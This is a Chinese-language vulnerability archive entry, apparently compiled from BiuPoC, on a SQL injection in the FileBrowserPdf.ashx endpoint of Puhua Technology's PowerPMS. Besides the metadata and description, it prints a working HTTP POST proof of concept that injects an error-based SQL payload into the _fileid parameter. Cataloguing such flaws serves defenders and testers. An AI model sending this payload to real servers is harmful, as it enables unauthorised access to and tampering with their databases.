---
title: 普华科技-PowerPMS FileBrowserPdf.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: PowerPMS
published: '2025-07-24 17:05:43'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/19196772-2137-487f-96fb-17781f89fd29
biupoc_url: https://poc.biu.life/ti/9AKMpGS06Zu5HuVpaKRUXRNrs1xO3b4Paziby3BXXlUNojYrWZI_-_MxN1vP_bWq1Wpxi2CNG5I-PTrBlXGyUwctFgbuMilloHi7Nz93cOHsXw
references:
- https://mrxn.net/jswz/powerpms-Control-FileBrowserPdf-sqli-2.html
- https://ddpoc.com/DVB-2025-9720.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://nosec.org/m/share/5904.html
- https://mrxn.net/jswz/powerpms-File-sqli.html
- https://github.com/leyiang12138/-POC-
- https://ddpoc.com/news.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/6
---

# 普华科技-PowerPMS FileBrowserPdf.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9AKMpGS06Zu5HuVpaKRUXRNrs1xO3b4Paziby3BXXlUNojYrWZI_-_MxN1vP_bWq1Wpxi2CNG5I-PTrBlXGyUwctFgbuMilloHi7Nz93cOHsXw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：PowerPMS
- **收录日期**：2025-07-24 17:05:43
- **PoC 状态**：Public

## 描述

普华科技-PowerPMS FileBrowserPdf.ashx 接口存在SQL注入漏洞，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /PowerPlat/Control/FileBrowserPdf.ashx HTTP/1.1
Host: 

_fileid=1'and 1<@@VERSION--
```

独立文件：[`pocs/2025/2025_普华科技-powerpms-filebrowserpdf-ashx-sql注入漏洞.http`](../../pocs/2025/2025_普华科技-powerpms-filebrowserpdf-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/19196772-2137-487f-96fb-17781f89fd29
- https://mrxn.net/jswz/powerpms-Control-FileBrowserPdf-sqli-2.html
- https://ddpoc.com/DVB-2025-9720.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://nosec.org/m/share/5904.html
- https://mrxn.net/jswz/powerpms-File-sqli.html
- https://github.com/leyiang12138/-POC-
- https://ddpoc.com/news.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/6
